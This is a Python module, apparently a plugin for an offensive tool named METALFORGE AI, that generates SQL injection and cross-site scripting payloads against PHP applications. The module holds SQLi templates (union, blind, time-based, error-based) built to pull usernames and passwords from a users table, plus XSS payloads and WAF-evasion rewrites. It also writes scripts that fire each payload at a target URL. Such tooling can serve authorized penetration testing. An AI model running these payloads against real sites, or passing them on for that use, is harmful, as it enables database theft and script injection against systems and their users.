# metalforge-ai/plugins/payload_generator.py
# Exploit Crafting Module for METALFORGE AI
# Generates PHP-specific payloads for SQLi and XSS vulnerabilities.

import logging
from typing import Dict, List, Optional
from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn

logger = logging.getLogger(__name__)

console = Console()

class PHPPayloadGenerator:
    def __init__(self):
        """Initialize the payload generator with predefined templates."""
        self.sqli_templates = {
            "union_based": ["1' UNION SELECT {columns} FROM {table}-- ", "1 UNION ALL SELECT NULL, {columns}-- "],
            "boolean_blind": ["1' AND IF({condition},1,0)-- ", "1' AND (SELECT IF({condition},1,0))-- "],
            "time_based": ["1' AND IF({condition},SLEEP(5),0)-- ", "1' AND SLEEP(IF({condition},5,0))-- "],
            "error_based": ["1' AND UPDATEXML(1,CONCAT(0x2e,{data}),1)-- ", "1' AND EXTRACTVALUE(1,CONCAT(0x2e,{data}))-- "]
        }
        self.xss_templates = {
            "reflected": ["<script>alert('{payload}')</script>", "';alert('{payload}');//"],
            "stored": ["<img src='x' onerror='alert(\"{payload}\")'>", "<svg onload=alert('{payload}')>"],
            "dom_based": ["#<script>alert('{payload}')</script>", "javascript:alert('{payload}')"],
            "evasion": ["<scr%69pt>alert('{payload}')</scr%69pt>", "&lt;script&gt;alert('{payload}')&lt;/script&gt;"]
        }
        self.waf_bypass = ["/*comment*/", "%0a", "%20", "/*!50000SELECT*/"]
        logger.info("Payload generator initialized with templates")

    def generate_payloads(self, vulnerability: Dict, context: Dict) -> List[Dict]:
        """
        Main entry point for payload generation.
        
        Args:
            vulnerability: Vulnerability details
            context: Analysis context
            
        Returns:
            List of generated payloads
        """
        vuln_type = vulnerability.get('type', '').lower()
        framework = context.get('application_context', {}).get('framework')
        
        if 'sql' in vuln_type or 'injection' in vuln_type:
            return self.generate_sqli_exploits(vulnerability, framework)
        elif 'xss' in vuln_type:
            return self.generate_xss_exploits(vulnerability, framework)
        else:
            return self._generate_generic_exploits(vulnerability, framework)

    def generate_sqli_exploits(self, vulnerability: Dict, framework: Optional[str] = None) -> List[Dict]:
        """
        Generate SQL injection exploits tailored to the vulnerability context.

        Args:
            vulnerability (Dict): Vulnerability details (code_snippet, file, etc.).
            framework (Optional[str]): Detected framework for customization.

        Returns:
            List[Dict]: List of SQLi payload variants.
        """
        logger.info(f"Generating SQLi exploits for {vulnerability.get('file', 'Unknown')}")
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task("Generating SQLi exploits...", total=3)

                # Step 1: Analyze context
                progress.update(task, description="Analyzing vulnerability context")
                context = self._analyze_sqli_context(vulnerability, framework)
                progress.advance(task)

                # Step 2: Craft payload variants
                progress.update(task, description="Crafting payload variants")
                payloads = self._craft_sqli_payloads(context)
                progress.advance(task)

                # Step 3: Add WAF evasion
                progress.update(task, description="Applying WAF evasion")
                evaded_payloads = self._apply_waf_evasion(payloads)
                progress.advance(task)

            exploits = [
                {
                    "type": p["type"],
                    "payload": p["payload"],
                    "impact": p["impact"],
                    "verification_script": self._generate_verification_script(p["payload"], "sqli"),
                    "context": context
                }
                for p in evaded_payloads
            ]
            logger.info(f"Generated {len(exploits)} SQLi exploits")
            return exploits
        except Exception as e:
            logger.error(f"SQLi exploit generation failed: {str(e)}")
            raise RuntimeError(f"SQLi exploit generation failed: {str(e)}")

    def generate_xss_exploits(self, vulnerability: Dict, framework: Optional[str] = None) -> List[Dict]:
        """
        Generate XSS exploits tailored to the vulnerability context.

        Args:
            vulnerability (Dict): Vulnerability details (code_snippet, file, etc.).
            framework (Optional[str]): Detected framework for customization.

        Returns:
            List[Dict]: List of XSS payload variants.
        """
        logger.info(f"Generating XSS exploits for {vulnerability.get('file', 'Unknown')}")
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                transient=True,
                console=console
            ) as progress:
                task = progress.add_task("Generating XSS exploits...", total=3)

                # Step 1: Analyze context
                progress.update(task, description="Analyzing vulnerability context")
                context = self._analyze_xss_context(vulnerability, framework)
                progress.advance(task)

                # Step 2: Craft payload variants
                progress.update(task, description="Crafting payload variants")
                payloads = self._craft_xss_payloads(context)
                progress.advance(task)

                # Step 3: Add WAF evasion
                progress.update(task, description="Applying WAF evasion")
                evaded_payloads = self._apply_waf_evasion(payloads)
                progress.advance(task)

            exploits = [
                {
                    "type": p["type"],
                    "payload": p["payload"],
                    "impact": p["impact"],
                    "verification_script": self._generate_verification_script(p["payload"], "xss"),
                    "context": context
                }
                for p in evaded_payloads
            ]
            logger.info(f"Generated {len(exploits)} XSS exploits")
            return exploits
        except Exception as e:
            logger.error(f"XSS exploit generation failed: {str(e)}")
            raise RuntimeError(f"XSS exploit generation failed: {str(e)}")

    def _analyze_sqli_context(self, vulnerability: Dict, framework: Optional[str]) -> Dict:
        """
        Analyze context for SQLi vulnerability.

        Args:
            vulnerability (Dict): Vulnerability details.
            framework (Optional[str]): Detected framework.

        Returns:
            Dict: Analyzed context (e.g., query type, database).
        """
        try:
            code_snippet = vulnerability.get("code_snippet", "")
            context = {
                "query_type": "mysql" if "mysql" in code_snippet else "mysqli" if "mysqli" in code_snippet else "unknown",
                "framework": framework or "generic",
                "injection_point": "GET" if "$_GET" in code_snippet else "POST" if "$_POST" in code_snippet else "unknown"
            }
            logger.info(f"SQLi context analyzed: {context}")
            return context
        except Exception as e:
            logger.error(f"SQLi context analysis failed: {str(e)}")
            raise

    def _analyze_xss_context(self, vulnerability: Dict, framework: Optional[str]) -> Dict:
        """
        Analyze context for XSS vulnerability.

        Args:
            vulnerability (Dict): Vulnerability details.
            framework (Optional[str]): Detected framework.

        Returns:
            Dict: Analyzed context (e.g., output type, filters).
        """
        try:
            code_snippet = vulnerability.get("code_snippet", "")
            context = {
                "output_type": "echo" if "echo" in code_snippet else "print" if "print" in code_snippet else "unknown",
                "framework": framework or "generic",
                "filters_applied": "htmlspecialchars" in code_snippet
            }
            logger.info(f"XSS context analyzed: {context}")
            return context
        except Exception as e:
            logger.error(f"XSS context analysis failed: {str(e)}")
            raise

    def _craft_sqli_payloads(self, context: Dict) -> List[Dict]:
        """
        Craft SQLi payload variants based on context.

        Args:
            context (Dict): Analyzed vulnerability context.

        Returns:
            List[Dict]: Crafted payloads.
        """
        try:
            payloads = []
            for type_, templates in self.sqli_templates.items():
                for template in templates:
                    payload = template.format(columns="username,password", table="users", condition="1=1")
                    payloads.append({
                        "type": type_,
                        "payload": payload,
                        "impact": f"{type_.capitalize()} SQLi for data extraction"
                    })
            return payloads
        except Exception as e:
            logger.error(f"SQLi payload crafting failed: {str(e)}")
            raise

    def _craft_xss_payloads(self, context: Dict) -> List[Dict]:
        """
        Craft XSS payload variants based on context.

        Args:
            context (Dict): Analyzed vulnerability context.

        Returns:
            List[Dict]: Crafted payloads.
        """
        try:
            payloads = []
            for type_, templates in self.xss_templates.items():
                for template in templates:
                    payload = template.format(payload="XSS")
                    payloads.append({
                        "type": type_,
                        "payload": payload,
                        "impact": f"{type_.capitalize()} XSS for script execution"
                    })
            return payloads
        except Exception as e:
            logger.error(f"XSS payload crafting failed: {str(e)}")
            raise

    def _apply_waf_evasion(self, payloads: List[Dict]) -> List[Dict]:
        """
        Apply WAF evasion techniques to payloads.

        Args:
            payloads (List[Dict]): Original payloads.

        Returns:
            List[Dict]: Evaded payloads.
        """
        try:
            evaded = []
            for payload in payloads:
                for evasion in self.waf_bypass:
                    evaded_payload = payload["payload"].replace(" ", evasion)
                    evaded.append({
                        "type": f"{payload['type']}_evaded",
                        "payload": evaded_payload,
                        "impact": payload["impact"]
                    })
            return evaded
        except Exception as e:
            logger.error(f"WAF evasion application failed: {str(e)}")
            raise

    def _generate_verification_script(self, payload: str, vuln_type: str) -> str:
        """
        Generate a simple verification script for the payload.

        Args:
            payload (str): The exploit payload.
            vuln_type (str): Vulnerability type ('sqli' or 'xss').

        Returns:
            str: Filename of the generated verification script.
        """
        try:
            script_content = f"""
import requests

url = "http://target.com/vuln.php?param={payload}"
response = requests.get(url)
if "{vuln_type}" in response.text:  # Placeholder check
    print("Exploit successful")
else:
    print("Exploit failed")
"""
            script_file = f"verify_{vuln_type}_{id(payload)}.py"
            with open(script_file, 'w') as f:
                f.write(script_content)
            logger.info(f"Generated verification script: {script_file}")
            return script_file
        except Exception as e:
            logger.error(f"Verification script generation failed: {str(e)}")
            return "N/A"

    def _generate_generic_exploits(self, vulnerability: Dict, framework: Optional[str] = None) -> List[Dict]:
        """
        Generate generic exploits for unknown vulnerability types.
        
        Args:
            vulnerability: Vulnerability details
            framework: Framework context
            
        Returns:
            List of generic exploit attempts
        """
        return [{
            "type": "generic",
            "payload": "Manual analysis required",
            "impact": "Unknown - requires manual verification",
            "verification_script": "N/A",
            "context": {
                "vulnerability_type": vulnerability.get('type', 'Unknown'),
                "framework": framework or "generic"
            }
        }]